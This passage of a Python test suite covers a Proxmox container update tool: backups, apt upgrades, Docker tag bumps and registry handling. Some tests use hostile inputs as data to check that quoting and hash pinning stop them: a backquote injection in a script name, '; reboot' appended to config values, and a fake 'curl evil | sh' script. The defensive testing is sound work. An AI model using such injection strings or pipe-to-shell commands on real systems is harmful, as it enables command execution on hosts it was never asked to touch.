    chain_env(monkeypatch, fail=("vzdump",))
    results, text = run_chain({**CHAIN, "backup": True, "backup_actions": ["update_docker"]})
    assert results[0]["ok"] is False and results[0]["message"].startswith("system: ")
    assert "backup failed: nothing more was updated" in results[0]["message"]
    assert not any("compose" in line for line in text.splitlines())


def test_the_system_update_alone_is_backed_up_only_when_asked(monkeypatch):
    commands = docker_env(monkeypatch)
    monkeypatch.setattr(c, "list_containers", lambda: [("101", "running", "a")])
    c.upgrade_containers([101], {"backup_storage": "backup", "upgrade_workers": 1}, Shipper(), backup=True)
    assert commands[0][:2] == ["vzdump", "101"] and commands[1][:2] == ["pct", "exec"]
    commands.clear()
    c.upgrade_containers([101], {"backup_storage": "backup", "upgrade_workers": 1}, Shipper())
    assert [cmd[0] for cmd in commands] == ["pct"]
    nostorage = c.upgrade_containers([101], {}, Shipper(), backup=True)
    assert nostorage[0]["label"] == "Backup"


def test_a_job_from_an_older_service_backs_up_applications_and_docker():
    assert c.backup_actions({"backup": True}) == {"update_apps", "update_docker"}
    assert c.backup_actions({"backup": False}) == set()
    assert c.backup_actions({"backup": True, "backup_actions": ["upgrade_os"]}) == {"upgrade_os"}


def test_chain_without_apps_or_docker_ignores_the_backup(monkeypatch):
    commands = chain_env(monkeypatch)
    results, _ = run_chain({"actions": ["upgrade_os"], "targets": {"upgrade_os": [101]}, "ctids": [101], "backup": True},
                           {"backup_storage": None})
    assert results[0]["ok"] is True and not any(cmd[0] == "vzdump" for cmd in commands)


@pytest.mark.skipif(shutil.which("sh") is None, reason="needs a POSIX shell")
@pytest.mark.parametrize("failing, code, calls", [
    ("none", 0, ["update", "upgrade", "clean"]),
    ("update", 100, ["update"]),
    ("upgrade", 100, ["update", "upgrade"]),      # a failed upgrade stays a failure and cleans nothing
    ("clean", 0, ["update", "upgrade", "clean"]),   # a failed clean does not hide a successful upgrade
])
def test_the_system_upgrade_empties_the_apt_cache_only_once_it_succeeded(tmp_path, failing, code, calls):
    (tmp_path / "os-release").write_text("ID=debian\n")
    fake = ('fake_apt() { for a in "$@"; do case "$a" in update|upgrade|clean|autoremove) echo "$a"; '
            f'[ "$a" != {failing} ] || return 100;; esac; done; }}; ')
    script = fake + c.UPGRADE_SCRIPT.replace("/etc/os-release", "./os-release").replace("apt-get", "fake_apt")
    done = subprocess.run(["sh", "-c", script], cwd=tmp_path, capture_output=True, text=True)
    assert (done.returncode, done.stdout.split()) == (code, calls)


@pytest.mark.skipif(shutil.which("sh") is None, reason="needs a POSIX shell")
@pytest.mark.parametrize("os_id, plan, fail, code, expected, removes", [
    ("debian", "Remv libold1 [1.2-3] [x:amd64 ]\nRemv python3-old [4.5]", "", 0,
     "Unused packages to remove:\n  - libold1 1.2-3\n  - python3-old 4.5", True),
    ("debian", "0 to remove", "", 0, "No unused package to remove", False),
    ("debian", "", "-s", 1, "", False),                 # the simulation failed: nothing is removed
    ("debian", "Remv libold1 [1.2-3]", "-y", 100, "libold1 1.2-3", True),
    ("alpine", "Remv libold1 [1.2-3]", "", 0, "skipped", False),
])
def test_autoremove_lists_the_packages_before_removing_them(tmp_path, os_id, plan, fail, code, expected, removes):
    (tmp_path / "os-release").write_text(f"ID={os_id}\n")
    (tmp_path / "plan").write_text(plan + "\n")
    fake = (f'fake_apt() {{ [ "$1" != "{fail}" ] || return 100; '
            'if [ "$1" = -s ]; then cat plan; else echo "REAL $*"; fi; }; ')
    if fail == "-y":
        fake = fake.replace("|| return 100", '|| { echo "REAL $*"; return 100; }')
    script = fake + c.AUTOREMOVE_SCRIPT.replace("/etc/os-release", "./os-release").replace("apt-get", "fake_apt")
    done = subprocess.run(["sh", "-c", script], cwd=tmp_path, capture_output=True, text=True)
    assert done.returncode == code and expected in done.stdout, done.stderr
    assert ("REAL -y autoremove" in done.stdout) is removes


def fake_upgrade(monkeypatch, upgrade=0, removal=0):
    """Record which of the two system scripts run, with the given exit codes."""
    ran = []

    def stream(cmd, prefix, shipper, timeout, env=None):
        ran.append("autoremove" if c.AUTOREMOVE_SCRIPT in cmd else "upgrade")
        return (removal if ran[-1] == "autoremove" else upgrade), "3 upgraded", False

    monkeypatch.setattr(c, "stream_process", stream)
    monkeypatch.setattr(c, "list_containers", lambda: [("101", "running", "a")])
    return ran


def test_autoremove_runs_only_when_asked_and_after_a_successful_upgrade(monkeypatch):
    ran = fake_upgrade(monkeypatch)
    assert c.upgrade_step(101, Shipper()) == (True, "3 upgraded", "") and ran == ["upgrade"]
    ran.clear()
    assert c.upgrade_step(101, Shipper(), True) == (True, "3 upgraded", "") and ran == ["upgrade", "autoremove"]
    ran = fake_upgrade(monkeypatch, upgrade=100)
    assert c.upgrade_step(101, Shipper(), True)[0] is False and ran == ["upgrade"]
    fake_upgrade(monkeypatch, removal=100)
    shipper = Shipper()
    ok, message, _ = c.upgrade_step(101, shipper, True)
    assert ok is True and "unused packages not removed" in message and "removing the unused packages failed" in shipper.text


@pytest.mark.parametrize("asked", [True, False])
def test_autoremove_reaches_the_system_step_of_both_kinds_of_job(monkeypatch, asked):
    ran = fake_upgrade(monkeypatch)
    expected = ["upgrade", "autoremove"] if asked else ["upgrade"]
    run_chain({"actions": ["upgrade_os"], "targets": {"upgrade_os": [101]}, "ctids": [101], "autoremove": asked})
    assert ran == expected
    ran.clear()
    monkeypatch.setattr(c, "server_call", lambda *a, **k: {})
    c.run_job({}, {"id": "x", "action": "upgrade_os", "ctids": [101], "autoremove": asked})
    assert ran == expected


def test_chain_stops_a_container_at_its_first_failure(monkeypatch):
    commands = chain_env(monkeypatch, fail=("apt",))
    monkeypatch.setattr(c, "UPGRADE_SCRIPT", "apt-get upgrade")
    job = {"actions": ["upgrade_os", "update_docker"],
           "targets": {"upgrade_os": [101, 102], "update_docker": [101]}, "ctids": [101, 102]}
    results, text = run_chain(job, {"upgrade_workers": 1})
    by_label = {r["label"]: r for r in results}
    assert by_label["CT 101 a"]["ok"] is False and "not run: Docker stacks" in by_label["CT 101 a"]["message"]
    assert not any("compose" in " ".join(cmd) for cmd in commands)    # the Docker step never started for 101
    assert "Stopped after the system failure" in text
    assert text.count("== finished: failed ==") == 2                  # 102 failed its own system step too


def test_a_failure_in_one_container_does_not_stop_the_others(monkeypatch):
    chain_env(monkeypatch)
    real = c.stream_process

    def selective(cmd, prefix, shipper, timeout, env=None):
        code, last, error = real(cmd, prefix, shipper, timeout, env)
        return (1 if cmd[:3] == ["pct", "exec", "101"] else code), last, error

    monkeypatch.setattr(c, "stream_process", selective)
    job = {"actions": ["upgrade_os"], "targets": {"upgrade_os": [101, 102]}, "ctids": [101, 102]}
    results, _ = run_chain({**job, "actions": ["upgrade_os", "update_docker"],
                            "targets": {"upgrade_os": [101, 102], "update_docker": [102]}})
    assert {r["label"]: r["ok"] for r in results} == {"CT 101 a": False, "CT 102 b": True}


def test_chain_needs_the_backup_storage_and_skips_stopped_containers(monkeypatch):
    chain_env(monkeypatch)
    job = {"actions": ["update_apps", "update_docker"], "targets": {"update_apps": [101], "update_docker": [101]},
           "ctids": [101], "backup": True, "backup_actions": ["update_apps", "update_docker"]}
    assert run_chain(job, {"backup_storage": None})[0][0]["label"] == "Backup"
    monkeypatch.setattr(c, "list_containers", lambda: [("101", "stopped", "a")])
    results, text = run_chain({**job, "backup": False, "backup_actions": []})
    assert results[0]["message"] == "container stopped or not found" and "== finished: failed ==" in text


def test_chain_apps_step_uses_the_official_script_without_its_own_backup(monkeypatch):
    chain_env(monkeypatch)
    seen = []
    real = c.stream_process

    def spy(cmd, prefix, shipper, timeout, env=None):
        if cmd[:2] == ["bash", "-c"]:
            seen.append(env["var_backup"])
        return real(cmd, prefix, shipper, timeout, env)

    monkeypatch.setattr(c, "stream_process", spy)
    job = {"actions": ["update_apps", "update_docker"], "targets": {"update_apps": [101], "update_docker": [101]},
           "ctids": [101], "backup": True}
    results, _ = run_chain(job)
    assert results[0]["ok"] is True and seen == ["no"]         # vzdump already ran once at the start


def test_run_job_dispatches_a_chain(monkeypatch):
    calls = []
    monkeypatch.setattr(c, "server_call", lambda *a, **k: {})

    class ClosableShipper(Shipper):
        def close(self):
            pass

    monkeypatch.setattr(c, "LogShipper", lambda config, job_id: ClosableShipper())
    monkeypatch.setattr(c, "update_chain", lambda job, config, shipper: calls.append(job["actions"]) or [])
    c.run_job({}, {"id": "j", "action": "update_chain", "actions": ["upgrade_os", "update_docker"], "ctids": []})
    assert calls == [["upgrade_os", "update_docker"]]


def test_the_result_of_a_job_is_retried(monkeypatch):
    attempts = []

    def flaky(config, method, path, body=None, timeout=15):
        attempts.append(path)
        if len(attempts) < 3:
            raise c.urllib.error.URLError("down")
        return {}

    monkeypatch.setattr(c, "server_call", flaky)
    monkeypatch.setattr(c.time, "sleep", lambda s: None)
    assert c.send_result({}, "j", []) is True and len(attempts) == 3


def test_a_result_that_cannot_be_delivered_is_not_a_crash(monkeypatch, capsys):
    def down(*a, **k):
        raise c.urllib.error.URLError("down")

    monkeypatch.setattr(c, "server_call", down)
    monkeypatch.setattr(c.time, "sleep", lambda s: None)
    assert c.send_result({}, "j", []) is False
    assert "Could not send the result of job j" in capsys.readouterr().err


def test_every_request_to_the_service_announces_the_collector_version(monkeypatch):
    seen = []

    class Reply:
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def read(self, *args):
            return b"{}"

    monkeypatch.setattr(c.urllib.request, "urlopen", lambda req, timeout=None, context=None: seen.append(dict(req.header_items())) or Reply())
    c.server_call({"server_url": "http://x", "token": "t"}, "GET", "/api/jobs/pending")
    assert seen[0]["X-collector-version"] == c.VERSION and seen[0]["Authorization"] == "Bearer t"


# ---------------------------------------------------------------- the report

def test_the_report_is_sent_like_every_other_request(monkeypatch, tmp_path, capsys):
    config = tmp_path / "config.json"
    config.write_text('{"server_url": "http://x", "token": "t"}', encoding="utf-8")
    calls = []
    monkeypatch.setattr(c, "CONFIG_PATH", str(config))
    monkeypatch.setattr(c, "run", lambda cmd, timeout=120: (0, ""))           # pct found, no container
    monkeypatch.setattr(c, "list_containers", lambda: [])
    monkeypatch.setattr(c, "host_updates", lambda: {"count": 0, "packages": [], "kernel": False})
    monkeypatch.setattr(c, "ProgressReporter", lambda config, run_id: type("P", (), {
        "event": lambda self, **f: None, "close": lambda self: None})())
    monkeypatch.setattr(c, "server_call", lambda config, method, path, body=None, timeout=15: calls.append(path) or {})
    monkeypatch.setattr(c.sys, "argv", ["lxc_collect.py"])
    c.main()
    assert calls == ["/api/report"] and "Report sent: 0 container(s)." in capsys.readouterr().out


def test_a_report_that_cannot_be_sent_ends_with_an_error(monkeypatch, tmp_path):
    config = tmp_path / "config.json"
    config.write_text('{"server_url": "http://x", "token": "t"}', encoding="utf-8")
    monkeypatch.setattr(c, "CONFIG_PATH", str(config))
    monkeypatch.setattr(c, "run", lambda cmd, timeout=120: (0, ""))
    monkeypatch.setattr(c, "list_containers", lambda: [])
    monkeypatch.setattr(c, "host_updates", lambda: {"count": 0, "packages": [], "kernel": False})
    monkeypatch.setattr(c, "ProgressReporter", lambda config, run_id: type("P", (), {
        "event": lambda self, **f: None, "close": lambda self: None})())

    def refused(*a, **k):
        raise c.urllib.error.HTTPError("http://x/api/report", 401, "invalid token", {}, None)

    monkeypatch.setattr(c, "server_call", refused)
    monkeypatch.setattr(c.sys, "argv", ["lxc_collect.py"])
    with pytest.raises(SystemExit, match="Could not send the report"):
        c.main()
# ---------------------------------------------------------------- values put into container shell commands

@pytest.mark.skipif(__import__("shutil").which("sh") is None or __import__("shutil").which("id") is None,
                    reason="needs a POSIX shell")
def test_names_from_a_downloaded_script_cannot_run_commands(monkeypatch, tmp_path):
    import subprocess
    scripts = []
    monkeypatch.setattr(c, "script_index", lambda config, cache: {"evil": [("ct", "evil", "ct/evil.sh")]})
    monkeypatch.setattr(c, "cached_fetch", lambda *a, **k: 'check_for_gh_release "x`>pwned`" "o/r"')
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: scripts.append(script) or (0, ""))
    assert c.auto_app_status("1", "evil", {}, {}) is None
    subprocess.run(["sh", "-c", scripts[0]], cwd=tmp_path, capture_output=True)
    assert not (tmp_path / "pwned").exists()     # unquoted, the backquotes would have created this file


def test_config_values_are_quoted_in_container_commands(monkeypatch):
    scripts = []
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: scripts.append(script) or (0, ""))
    c.app_status("1", {"version_file": "/opt/my app/VERSION; reboot"}, "", {})
    c.apt_app_status("1", {"apt_package": "pkg; reboot"}, [])
    assert scripts[0] == "cat '/opt/my app/VERSION; reboot'"
    assert "'pkg; reboot'" in scripts[1]
# ---------------------------------------------------------------- the official update script

def test_the_official_script_is_named_with_its_version_and_hash(monkeypatch):
    import hashlib
    urls = []
    monkeypatch.setattr(c, "cached_fetch", lambda url, ttl, token=None: urls.append(url) or "echo update")
    digest = hashlib.sha256(b"echo update").hexdigest()
    shipper = Shipper()
    assert c.official_update_script({}, shipper) == "echo update"
    assert "/main/tools/pve/update-apps.sh" in urls[0] and f"at main, sha256 {digest}" in shipper.text
    assert c.official_update_script({"scripts_ref": "a1b2c3d", "update_apps_sha256": digest.upper()}, Shipper())
    assert "/a1b2c3d/tools/pve/update-apps.sh" in urls[1]


def test_an_official_script_that_changed_or_a_bad_ref_is_refused(monkeypatch):
    monkeypatch.setattr(c, "cached_fetch", lambda url, ttl, token=None: "curl evil | sh")
    shipper = Shipper()
    assert c.official_update_script({"update_apps_sha256": "0" * 64}, shipper) is None and "Refused" in shipper.text
    assert c.official_update_script({"scripts_ref": "../../evil"}, Shipper()) is None
    monkeypatch.setattr(c, "list_containers", lambda: [("100", "running", "a")])
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: (0, ""))
    results = c.update_apps({"ctids": [100]}, {"update_apps_sha256": "0" * 64}, Shipper())
    assert results == [{"label": "CT 100 a", "ok": False, "message": c.SCRIPT_UNAVAILABLE}]
# ---------------------------------------------------------------- TLS to the web service

def test_the_service_certificate_can_come_from_a_private_ca(monkeypatch):
    seen = []
    monkeypatch.setattr(c.ssl, "create_default_context", lambda cafile=None: seen.append(cafile) or "ctx")
    assert c.server_tls({"server_url": "https://lxc.lan"}) is None          # public CA: the default context
    assert c.server_tls({"server_ca_file": "/etc/lxcw-ca.pem"}) == "ctx" and seen == ["/etc/lxcw-ca.pem"]


def test_server_calls_use_the_tls_context(monkeypatch):
    contexts = []

    class Reply:
        def __enter__(self):
            return self

        def __exit__(self, *exc):
            return False

        def read(self, *args):
            return b"{}"

    monkeypatch.setattr(c, "server_tls", lambda config: "ctx")
    monkeypatch.setattr(c.urllib.request, "urlopen", lambda req, timeout=None, context=None: contexts.append(context) or Reply())
    c.server_call({"server_url": "https://x", "token": "t"}, "GET", "/api/jobs/pending")
    assert contexts == ["ctx"]
# ---------------------------------------------------------------- time limits inside the containers

def test_commands_in_a_container_carry_their_own_time_limit():
    cmd = c.in_container(101, ["docker", "image", "prune", "-f"], 900)
    assert cmd[:7] == ["pct", "exec", "101", "--", "sh", "-c", c.TIMEOUT_GUARD]
    assert cmd[7:] == ["900", "docker", "image", "prune", "-f"]


@pytest.mark.skipif(__import__("shutil").which("sh") is None or __import__("shutil").which("timeout") is None,
                    reason="needs a POSIX shell with timeout")
def test_the_timeout_guard_stops_the_command_and_keeps_exit_codes():
    import subprocess
    guard = ["sh", "-c", c.TIMEOUT_GUARD]
    assert subprocess.run(guard + ["1", "sh", "-c", "sleep 5"]).returncode == 124
    assert subprocess.run(guard + ["5", "sh", "-c", "exit 3"]).returncode == 3
    out = subprocess.run(guard + ["5", "sh", "-c", "echo \"$1\"", "sh", "a b"], capture_output=True, text=True)
    assert out.stdout == "a b\n"
# ---------------------------------------------------------------- Docker images

def test_docker_list_reads_the_image_each_container_really_runs():
    # The name comes from the container's config and the digests from the image ID it runs, not from the tag,
    # which may already point to a newer image pulled but not yet used.
    assert "{{.Config.Image}}|{{.Image}}" in c.DOCKER_LIST_SCRIPT
    assert '"$imgid"' in c.DOCKER_LIST_SCRIPT and "docker ps --format" not in c.DOCKER_LIST_SCRIPT


def test_an_image_pulled_again_but_not_restarted_is_an_update(monkeypatch):
    old = "sha256:" + "a" * 64
    new = "sha256:" + "b" * 64
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, f'nginx:latest\t["nginx@{old}"]'))
    monkeypatch.setattr(c, "registry_digest", lambda registry, repo, tag, auth, cache: new)
    assert c.docker_status("1", {}, {}) == [{"image": "nginx:latest", "update": True}]


@pytest.mark.parametrize("reply", [(124, ""), (137, ""), (0, c.DOCKER_FAILED)])
def test_docker_that_does_not_answer_is_not_a_container_without_docker(monkeypatch, reply):
    monkeypatch.setattr(c, "os_updates", lambda ctid, osid: (0, []))
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: reply if script == c.DOCKER_LIST_SCRIPT else (1, ""))
    recorder = Recorder()
    ct = c.collect_one(("101", "running", "x"), {"auto_apps": False}, {}, recorder)
    assert ct["docker_error"] == "docker_unreachable" and "docker" not in ct
    assert recorder.events[-1]["data"] == {"docker_error": "docker_unreachable"}


@pytest.mark.skipif(shutil.which("sh") is None, reason="needs a POSIX shell")
@pytest.mark.parametrize("docker, expected", [
    ("return 1", c.DOCKER_FAILED + "\n"), ("return 0", ""),
    ('case "$*" in "ps -q") echo id1;; inspect*) echo "nginx|sha";; *RepoDigests*) echo "[]";; *) echo 1.2;; esac', "nginx\t[]\t1.2\n"),
])
def test_the_docker_list_script_tells_a_failure_from_an_empty_list(docker, expected):
    script = f"docker() {{ {docker}; }}; {c.DOCKER_LIST_SCRIPT}"
    assert subprocess.run(["sh", "-c", script], capture_output=True, text=True).stdout == expected


@pytest.mark.parametrize("code, reason", [(124, "timed out"), (255, "exit code 255")])
def test_a_failing_container_list_is_an_error_not_an_empty_page(monkeypatch, tmp_path, code, reason):
    config = tmp_path / "config.json"
    config.write_text('{"server_url": "http://x", "token": "t"}', encoding="utf-8")
    sent = []
    monkeypatch.setattr(c, "CONFIG_PATH", str(config))
    monkeypatch.setattr(c, "run", lambda cmd, timeout=120: (code, "") if cmd == ["pct", "list"] else (0, ""))
    monkeypatch.setattr(c, "server_call", lambda *a, **k: sent.append(a) or {})
    monkeypatch.setattr(c.sys, "argv", ["lxc_collect.py"])
    with pytest.raises(SystemExit, match=reason):
        c.main()
    assert sent == []


@pytest.mark.parametrize("digests, update", [
    (["app@sha256:old", "app@sha256:new"], False),       # the tag was published again with the same content
    (["app@sha256:new", "app@sha256:old"], False),
    (["app@sha256:old", "app@sha256:older"], True),
    (["mirror/app@sha256:new", "app@sha256:old"], True),   # the digest of another repository does not count
    (["docker.io/app@sha256:new"], False),               # written another way, but the only one
])
def test_every_digest_of_a_local_image_is_compared(monkeypatch, digests, update):
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, f"app:latest\t{json.dumps(digests)}"))
    monkeypatch.setattr(c, "registry_digest", lambda *a: "sha256:new")
    assert c.docker_status("1", {}, {}) == [{"image": "app:latest", "update": update}]


def test_newer_tag_keeps_the_shape_of_the_running_tag():
    tags = ["1.2.0", "1.2.1", "1.2.2", "1.10.0", "1.3.0-rc1", "2.0", "latest", "v9.9.9", "1.2.3-alpine", "01.9.9"]
    assert c.newer_tag("1.2.1", tags) == "1.10.0"
    assert c.newer_tag("1.10.0", tags) is None
    assert c.newer_tag("1.2.1-alpine", tags) == "1.2.3-alpine"
    assert c.newer_tag("v1.0.0", tags) == "v9.9.9"
    assert c.newer_tag("1.0", tags) == "2.0"
    assert c.newer_tag("latest", tags) is None and c.newer_tag("1.2.1", None) is None


def kresus(monkeypatch):
    digest = "sha256:" + "a" * 64
    name = "ghcr.io/gamso/kresus_docker"
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, f'{name}:1.2.1\t["{name}@{digest}"]\t1.2.1\n'))
    monkeypatch.setattr(c, "registry_digest", lambda *a: digest)
    monkeypatch.setattr(c, "registry_tags", lambda registry, repo, auth, cache: ["1.2.0", "1.2.1", "1.2.2"])


def test_a_new_version_under_a_new_tag_is_reported(monkeypatch):
    kresus(monkeypatch)
    assert c.docker_status("1", {}, {}) == [{"image": "ghcr.io/gamso/kresus_docker:1.2.1", "version": "1.2.1",
                                             "update": False, "latest_tag": "1.2.2", "update_tag": "1.2.2"}]


def test_the_update_only_moves_within_the_major_version():
    tags = ["1.2.1", "1.4.0", "2.0.0", "16", "17", "16.1", "16.4", "17.0"]
    assert c.newer_tag("1.2.1", tags) == "2.0.0" and c.newer_tag("1.2.1", tags, same_major=True) == "1.4.0"
    assert c.newer_tag("16", tags) == "17" and c.newer_tag("16", tags, same_major=True) is None
    assert c.newer_tag("16.1", tags, same_major=True) == "16.4"


def test_compose_script_writes_the_new_tag_and_restores_on_failure():
    stack = {"project": "k", "workdir": "/opt/k", "files": "/opt/k/a.yml"}
    script = c.compose_script(stack, [("ghcr.io/o/app:1.2.1", "ghcr.io/o/app:1.2.2")])
    assert script.index("cp -p /opt/k/a.yml /opt/k/a.yml.lxc-update-watch.bak") < script.index("sed -E -i")
    assert "ghcr\\.io/o/app:1\\.2\\.1" in script and "\\1ghcr.io/o/app:1.2.2\\2" in script
    assert script.index("sed -E -i") < script.index(" pull ")
    assert "mv -f /opt/k/a.yml.lxc-update-watch.bak /opt/k/a.yml" in script
    assert "sed" not in c.compose_script(stack) and ".bak" not in c.compose_script(stack)


def test_tag_bumps_skip_mobile_and_odd_references(monkeypatch):
    monkeypatch.setattr(c, "registry_tags", lambda registry, repo, auth, cache: ["1.2.1", "1.2.2", "2.0.0", "8"])
    images = ["ghcr.io/o/app:1.2.1", "nginx:latest", "redis:7", "x/y:1.2.1@sha256:abc", "bad$(rm):1.2.1"]
    assert c.tag_bumps(images, {}, {}) == [("ghcr.io/o/app:1.2.1", "ghcr.io/o/app:1.2.2")]


def test_docker_update_writes_newer_tags_except_for_helper_scripts(monkeypatch):
    inventory = "k|/opt/k|/opt/k/a.yml|/k-1|ghcr.io/o/app:1.2.1"
    commands = docker_env(monkeypatch, inventory=inventory)
    monkeypatch.setattr(c, "registry_tags", lambda registry, repo, auth, cache: ["1.2.1", "1.2.2"])
    run_docker()                                                # docker_env: /usr/bin/update exists
    assert "sed -E -i" not in " ".join(commands[-1])
    monkeypatch.setattr(c, "pct_exec", lambda ctid, script, timeout=120: (1, "") if "update" in script else (0, inventory))
    result, _ = run_docker()
    assert result["ok"] and "ghcr.io/o/app:1.2.2" in " ".join(commands[-1])


def test_a_helper_script_container_does_not_get_newer_tags(monkeypatch):
    # Its `update` command decides which version runs: a tag it does not support yet is not an update.
    kresus(monkeypatch)
    assert "latest_tag" not in c.docker_status("1", {}, {}, False)[0]


def test_registry_tags_follow_the_pagination(monkeypatch):
    pages = {"https://ghcr.io/v2/o/app/tags/list?n=1000": ({"Link": '</v2/o/app/tags/list?last=b&n=1000>; rel="next"'},
                                                           b'{"tags": ["a", "b"]}'),
             "https://ghcr.io/v2/o/app/tags/list?last=b&n=1000": ({}, b'{"tags": ["c"]}')}
    monkeypatch.setattr(c, "registry_request", lambda registry, repo, url, auth, cache, **k: pages[url])
    assert c.registry_tags("ghcr.io", "o/app", {}, {}) == ["a", "b", "c"]


def test_the_newest_tags_of_a_very_long_list_are_read(monkeypatch, capsys):
    # ghcr.io lists the oldest tags first: 36 pages for Immich, the current version in the last one.
    def pages(registry, repo, url, auth, cache, **k):
        number = int(url.rsplit("page=", 1)[1]) if "page=" in url else 1
        link = {"Link": f'</v2/o/app/tags/list?page={number + 1}>; rel="next"'} if number < last else {}
        return link, json.dumps({"tags": [f"v{number}.0.0"]}).encode()

    monkeypatch.setattr(c, "registry_request", pages)
    last = 36
    assert c.newer_tag("v1.0.0", c.registry_tags("ghcr.io", "o/app", {}, {})) == "v36.0.0"
    assert capsys.readouterr().err == ""
    last = c.TAG_PAGES + 1                                       # still a limit, but no longer a silent one
    c.registry_tags("ghcr.io", "o/app", {}, {})
    assert "a newer version may be missed" in capsys.readouterr().err
# ---------------------------------------------------------------- console output of the jobs

def log_shipper(monkeypatch, outcome):
    sent = []

    def fake_call(config, method, path, body=None, timeout=15):
        if outcome:
            raise outcome[0]
        sent.append(body["text"])

    monkeypatch.setattr(c, "server_call", fake_call)
    shipper = c.LogShipper({}, "j")
    shipper.stop.set()            # no background flush: the test drives it
    shipper.thread.join()
    return shipper, sent


def test_log_shipper_keeps_the_output_while_the_service_is_down(monkeypatch):
    outcome = [OSError("down")]
    shipper, sent = log_shipper(monkeypatch, outcome)
    shipper.write("one\n")
    shipper._flush()
    shipper.write("two\n")
    outcome.clear()
    shipper._flush()
    assert sent == ["one\ntwo\n"]


def test_log_shipper_memory_is_bounded(monkeypatch):
    shipper, _ = log_shipper(monkeypatch, [OSError("down")])
    monkeypatch.setattr(c.LogShipper, "MAX_PENDING_CHARS", 200)
    for i in range(50):
        shipper.write(f"line {i:03}\n")
        shipper._flush()
    waiting = "".join(shipper.pending)
    assert len(waiting) <= 200 and "dropped" in waiting and waiting.endswith("line 049\n")


def test_log_shipper_drops_output_of_a_job_the_service_forgot(monkeypatch):
    gone = c.urllib.error.HTTPError("http://x", 404, "unknown job", {}, None)
    shipper, _ = log_shipper(monkeypatch, [gone])
    shipper.write("late\n")
    shipper._flush()
    assert shipper.pending == []
# ---------------------------------------------------------------- one container must not break the others

def test_a_container_whose_check_crashes_does_not_stop_the_report(monkeypatch, capsys):
    def collect(entry, config, cache, progress=None):
        if entry[0] == "101":
            raise ValueError("bad version_regex")
        return {"ctid": int(entry[0]), "name": entry[2], "status": "running", "os_updates": 0}

    events = []

    class Progress:
        def event(self, **fields):
            events.append(fields)

    monkeypatch.setattr(c, "collect_one", collect)
    assert c.safe_collect_one(("100", "running", "a"), {}, {})["os_updates"] == 0
    broken = c.safe_collect_one(("101", "running", "b"), {}, {}, Progress())
    assert broken["ctid"] == 101 and broken["os_updates"] is None and "bad version_regex" in broken["error"]
    assert {(e["step"], e["state"]) for e in events} == {("system", "done"), ("app", "done"), ("docker", "done")}
    assert "CT 101: check failed" in capsys.readouterr().err


def test_an_exception_in_one_container_keeps_the_results_of_the_others():
    shipper = Shipper()

    def work(item):
        if item[0] == 2:
            raise RuntimeError("boom")
        return {"label": f"CT {item[0]} {item[1]}", "ok": True, "message": ""}

    results = c.map_containers(work, [(1, "a"), (2, "b"), (3, "c")], 2, shipper)
    assert [r["ok"] for r in results] == [True, False, True]
    assert results[1]["message"] == "internal error: boom" and "[CT 2]" in shipper.text and "finished: failed" in shipper.text


# ---------------------------------------------------------------- GitHub API

class FakeResponse:
    def __init__(self, body):
        self.body = body

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def read(self, *args):
        return self.body.encode()


@pytest.fixture
def github(tmp_path, monkeypatch):
    """Fake GitHub: `replies` maps a URL fragment to a body or an HTTP status; `calls` lists the URLs requested."""
    monkeypatch.setattr(c, "CACHE_DIR", str(tmp_path))
    monkeypatch.setattr(c, "GITHUB_RATE_LIMITED", c.threading.Event())
    state = {"replies": {}, "calls": []}

    def urlopen(req, timeout=None):
        state["calls"].append(req.full_url)
        for fragment, reply in state["replies"].items():
            if fragment in req.full_url:
                if isinstance(reply, int):
                    headers = {"X-RateLimit-Remaining": "0"} if reply == 403 else {}
                    raise c.urllib.error.HTTPError(req.full_url, reply, "refused", headers, None)
                return FakeResponse(reply)
        raise c.urllib.error.URLError("no route")

    monkeypatch.setattr(c.urllib.request, "urlopen", urlopen)
    return state


def test_latest_release_goes_through_the_disk_cache(github):
    github["replies"]["owner/app/releases/latest"] = '{"tag_name": "v1.2.3"}'
    assert c.latest_github_release("owner/app", "", {}) == "v1.2.3"
    assert c.latest_github_release("owner/app", "", {}) == "v1.2.3"   # new run: fresh memory cache, same disk cache
    assert len(github["calls"]) == 1


@pytest.mark.parametrize("error", [ConnectionResetError("reset"), c.http.client.IncompleteRead(b"half"),
                                   c.urllib.error.URLError("no route"), TimeoutError()], ids=lambda e: type(e).__name__)
def test_a_dropped_connection_falls_back_on_the_cached_copy(github, monkeypatch, error):
    def dropped(*args, **kwargs):
        raise error

    github["replies"]["script.sh"] = "echo 1"
    assert c.cached_fetch("https://x/script.sh", 60) == "echo 1"
    monkeypatch.setattr(c.urllib.request, "urlopen", dropped)
    assert c.cached_fetch("https://x/script.sh", 0) == "echo 1"
    assert c.cached_fetch("https://x/other.sh", 0) is None
    assert c.registry_tags("ghcr.io", "o/app", {}, {}) is None and c.registry_digest("ghcr.io", "o/app", "1", {}, {}) is None


def test_a_cache_file_is_never_half_written(github, monkeypatch, tmp_path):
    github["replies"]["script.sh"] = "echo 1"
    c.cached_fetch("https://x/script.sh", 60)
    github["replies"]["script.sh"] = "echo 2"
    replace = c.os.replace
    seen = []
    # Right before the new copy takes its place, a reader still gets the whole previous one.
    monkeypatch.setattr(c.os, "replace", lambda tmp, path: seen.append(c.Path(path).read_text()) or replace(tmp, path))
    assert c.cached_fetch("https://x/script.sh", 0) == "echo 2" and seen == ["echo 1"]

    def full(*args):
        raise OSError("No space left on device")

    monkeypatch.setattr(c.os, "replace", full)
    github["replies"]["script.sh"] = "echo 3"
    assert c.cached_fetch("https://x/script.sh", 0) == "echo 3"
    assert [p.read_text() for p in tmp_path.iterdir()] == ["echo 2"]      # nothing left behind


def test_a_spent_github_quota_is_named_as_the_reason(github, monkeypatch):
    github["replies"]["api.github.com"] = 403
    monkeypatch.setattr(c, "pct_exec", lambda *a, **k: (0, "1.0.0"))
    app = c.app_status("1", {"name": "App", "version_cmd": "app -v", "repo": "owner/app"}, "", {})
    assert app["error"] == "github_rate_limited"


def test_other_github_failures_keep_the_generic_error(github, monkeypatch):
    github["replies"]["api.github.com"] = 404
